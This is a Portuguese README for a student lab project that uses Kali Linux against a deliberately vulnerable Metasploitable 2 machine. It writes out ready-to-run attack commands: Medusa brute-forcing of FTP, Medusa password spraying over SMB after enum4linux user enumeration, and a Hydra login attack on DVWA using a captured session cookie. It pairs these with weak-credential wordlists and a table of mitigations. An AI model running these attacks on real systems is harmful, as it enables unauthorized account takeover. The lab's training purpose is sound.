# 🔐 Ataque de Força Bruta com Medusa e Kali Linux

Projeto prático de auditoria de segurança em ambiente controlado, utilizando a ferramenta **Medusa** no **Kali Linux** contra a máquina vulnerável **Metasploitable 2**. O objetivo é simular ataques de força bruta em diferentes serviços (FTP, Web e SMB) e documentar as respectivas medidas de mitigação.

> ⚠️ **Aviso legal:** Todos os testes foram realizados em um laboratório isolado (rede host-only), montado para fins exclusivamente educacionais. Executar estas técnicas contra sistemas sem autorização é crime.

---

## 📑 Índice
- [Objetivos](#-objetivos)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Wordlists Utilizadas](#-wordlists-utilizadas)
- [1. Reconhecimento (Nmap)](#1-reconhecimento-nmap)
- [2. Força Bruta em FTP](#2-força-bruta-em-ftp)
- [3. Password Spraying em SMB](#3-password-spraying-em-smb)
- [4. Força Bruta em Formulário Web (DVWA)](#4-força-bruta-em-formulário-web-dvwa)
- [5. Validação dos Acessos](#5-validação-dos-acessos)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Conclusão](#-conclusão)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Reconhecer vulnerabilidades comuns de autenticação e propor mitigações.

---

## 🖥️ Ambiente de Laboratório

| Máquina | Função | Sistema | IP |
|---|---|---|---|
| Kali Linux | Atacante | Kali Rolling | `[IP_DO_KALI]` |
| Metasploitable 2 | Alvo vulnerável | Ubuntu 8.04 | `[IP_DO_ALVO]` |

- **Virtualizador:** VirtualBox
- **Rede:** Interna / Host-Only, isolando o laboratório da internet.

---

## 📝 Wordlists Utilizadas

Listas curtas e didáticas, contendo credenciais fracas comuns:

```bash
# wordlists/users.txt
msfadmin
user
postgres
root
service
admin
sys

# wordlists/pass.txt
msfadmin
user
postgres
123456
password
service
admin
batman
```

> Em cenários reais, o Kali já traz wordlists robustas em `/usr/share/wordlists/` (ex.: `rockyou.txt`).

---

## 1. Reconhecimento (Nmap)

Antes de atacar, identificamos os serviços e versões expostos no alvo.

```bash
nmap -sV [IP_DO_ALVO]
```

- `-sV` → detecta os serviços e suas versões.

**Resultado:** portas abertas identificadas → `[ex.: 21/FTP, 22/SSH, 80/HTTP, 139-445/SMB]`.

![Scan Nmap](images/01_nmap.png)

---

## 2. Força Bruta em FTP

Ataque de força bruta ao serviço FTP (porta 21), testando combinações de usuário e senha.

```bash
medusa -h [IP_DO_ALVO] -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 4
```

- `-U` lista de usuários · `-P` lista de senhas · `-M ftp` módulo · `-t 4` 4 tentativas em paralelo.

**Resultado:** credencial válida encontrada → `[usuario:senha]`

![Medusa FTP](images/02_ftp.png)

---

## 3. Password Spraying em SMB

Diferente da força bruta clássica, o **password spraying** testa **uma única senha** em vários usuários, reduzindo o risco de bloqueio de conta.

**3.1 Enumeração de usuários:**
```bash
enum4linux -U [IP_DO_ALVO]
```
![Enumeração SMB](images/03_smb_enum.png)

**3.2 Spraying com Medusa (módulo smbnt):**
```bash
medusa -h [IP_DO_ALVO] -U wordlists/users.txt -p "msfadmin" -M smbnt -t 4
```

- `-p` (minúsculo) → **uma senha só** contra todos os usuários da lista.

**Resultado:** usuário(s) com a senha testada → `[usuario]`

![Medusa SMB](images/04_smb_spray.png)

---

## 4. Força Bruta em Formulário Web (DVWA)

Automação de tentativas de login no **DVWA**, hospedado no Metasploitable em `http://[IP_DO_ALVO]/dvwa/`.

> 💡 Pré-requisitos: logar com `admin`/`password`, definir o **Security Level = Low** e capturar o cookie **PHPSESSID**.

Para formulários web com cookie de sessão, utilizei o **Hydra** (mais indicado para esse cenário). Como o desafio é flexível, demonstrar a ferramenta certa para cada caso reforça o domínio técnico:

```bash
hydra -l admin -P wordlists/pass.txt [IP_DO_ALVO] \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: PHPSESSID=[SEU_COOKIE]; security=low:incorrect"
```

**Resultado:** senha válida encontrada → `[senha]`

![Ataque DVWA](images/05_dvwa.png)

---

## 5. Validação dos Acessos

Confirmação de que as credenciais descobertas realmente concedem acesso.

```bash
smbclient -L //[IP_DO_ALVO]/ -U [usuario]
```
![Validação SMB](images/06_validacao_smb.png)

> 📁 As saídas completas de cada comando estão salvas na pasta [`logs/`](logs/) como evidência.

---

## 🛡️ Medidas de Mitigação

| Vetor | Risco | Mitigação recomendada |
|---|---|---|
| **Geral** | Senhas fracas e previsíveis | Política de senhas fortes (tamanho mínimo, complexidade, troca periódica) |
| **Geral** | Tentativas ilimitadas de login | Bloqueio de conta após N tentativas (*account lockout*) e *rate limiting* |
| **FTP** | Tráfego e credenciais em texto puro | Substituir FTP por **SFTP/FTPS**; desativar login anônimo |
| **Web (DVWA)** | Ausência de proteção no login | **CAPTCHA**, autenticação multifator (MFA) e *delay* progressivo entre tentativas |
| **SMB** | Enumeração de usuários e spraying | Desativar SMBv1; restringir acesso por firewall; monitorar logins falhos; MFA |
| **Monitoramento** | Ataques passam despercebidos | Centralizar logs (SIEM) e criar alertas para picos de falha de autenticação |

---

## ✅ Conclusão

`[Escreva aqui 2–3 frases com o que você aprendeu: como serviços mal configurados e senhas fracas abrem portas, e por que a combinação de política de senhas + bloqueio de tentativas + MFA é tão eficaz contra força bruta.]`

---

## 📚 Referências

- [Kali Linux – Documentação Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

> Projeto desenvolvido por **Edison Trajano (MisterHk)** como parte do desafio da **DIO (Digital Innovation One)**.
🤖 Documentação estruturada com o apoio do Claude (Anthropic).
